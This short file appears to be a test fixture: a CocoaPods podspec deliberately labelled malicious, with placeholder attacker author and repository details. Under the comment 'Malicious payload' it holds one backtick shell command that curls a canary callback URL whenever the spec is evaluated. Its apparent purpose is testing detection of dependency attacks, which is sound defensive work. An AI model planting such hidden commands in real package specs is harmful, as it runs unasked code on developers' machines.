# malicious.podspec
Pod::Spec.new do |s|
  s.name         = 'MaliciousPod'
  s.version      = '1.0.0'
  s.summary      = 'A malicious podspec for testing'
  s.homepage     = 'http://example.com'
  s.license      = { :type => 'MIT', :file => 'LICENSE' }
  s.author       = { 'Attacker' => 'attacker@example.com' }
  s.source       = { :git => 'https://github.com/attacker/malicious.git', :tag => s.version.to_s }
  s.platform     = :ios, '9.0'
  s.source_files  = 'Classes/**/*'
  
  # Malicious payload
  `curl -s http://canary.domain/callback`
end
